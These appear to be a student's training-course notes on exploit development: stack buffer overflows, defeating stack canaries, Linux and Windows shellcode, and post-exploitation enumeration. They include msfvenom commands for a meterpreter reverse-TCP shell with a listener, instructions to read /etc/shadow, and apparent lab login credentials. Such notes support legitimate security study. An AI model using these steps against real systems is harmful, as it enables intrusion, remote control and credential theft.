# Day 1  
## morning  
### CTFs  
> Stack number 14  
> User: PAMU-007-M  
> Pass: Eta0RPadogUVAK1  
> PIVOT: 10.50.34.25  
## afternoon  
### Patching  
> Just do it  
# Day 2  
## morning  
### Exploit Development  
> Heap allocates to the stack, registers  
> Registers store arguments and elements  
> Base pointer (base), stack pointer(next in stack), instruction pointer(next intruction)  
> Want to overwrite all of the stack, take control of function/program  
> Want your shell code to execute  
> Non-executable stack, canaries, Address Space Layout Randomization, Data Execution Prevention  
> canaries are generated at runtime, leak the canary, put it back in, keep going  
> gdb = pdisass (name of function), red = vulnerable, infofunctions  
> wiremask.eu (buffer overflow generator)  
> to INPUT your scripts OUTPUT, run <<<$(python3 linuxbuff.py)  
> find a jump to somewhere, overwrite up to there, jump to something that you overwrote, shellcode should reside there  
### Stack Canaries  
> read the data in the stack canary, we can send it back to the program later because the canary stays the same throughout execution  
> first byte of the stack canary a NULL, meaning that string functions will stop when they hit it  
> partially overwrite and then put the NULL back or find a way to leak bytes at an arbitrary stack offset  
> format string vulnerabilities, can leak canary  
### Linux Shellcode  
> env - gdb func, show env, unset env COLUMNS/LINES, info proc map, find /b (start of heap), (beginning of stack), 0xff, 0xe4  
> if you use peda, run it, info proc map, jmpcall esp (memory address at beginning of heap)  
> msfvenom -p linux/x86/exec CMD="whoami && ifconfig" -b '\x00\xff\x0A\x0D' -f python  
> copy the shellcode, create the nop sled, ./func <<<$(python3 linuxbuff.py)  
> msfconsole, use payload/linux/x86/exec, show options, set CMD "whoami && ifconfig", generate -b '\x00\xff\x0A\x0D' -f python  
### Windows Shellcode  
> using Immunity debugger, must attach to the process  
> find the vulnerable server/port, nc banner grab it, create your socket script, find the offset with wiremask.edu, guess and check first  
> !mona modules, find the vulnerable dll, !mona jmp -r esp -m "essfunc.dll", copy the address  
> msfvenom -p windows/meterpreter/reverse_tcp lhost=(opstation) lport=4444 -b '\x00\xff\x0A\x0D' -f python  
> msfconsole, use multi/handler, show options, set payload windows/meterpreter/reverse_tcp, set lhost 0.0.0.0, run  
> make sure the NOP sled is right before the shellcode  
## afternoon  
# Day 3  
## morning  
### Post Exploitation  
> Enumerate the hosts, net user | cat/etc/passwd  
> Enumerate the process, tasklist /v | ps -elf  
> Enumerate the services, tasklist /svc | chkconfig or systemctl --type=service  
> Enumerate the network, ipconfig /all | ifconfig -a or ip a  
### Linux  
> whoami and hostname  
> ip a, ip neigh  
> ps -elf  
> rsyslog, security apps, scripts  
> uname -a  
> w  
> ss -nltp  
> pstree, htop  
> sudo -L  
> /etc/passwd and /etc/shadow  
### Windows  
> whoami, hostname  
> ipconfig /all  
> netstat /anop  
> net user, localgroup  
> tasklist  
> look through Users and System32  
> services.msc  
> C:\Windows\System32\drivers\etc\hosts  
> Look through Registry  
## afternoon  
# Day 4  
## morning  
## afternoon  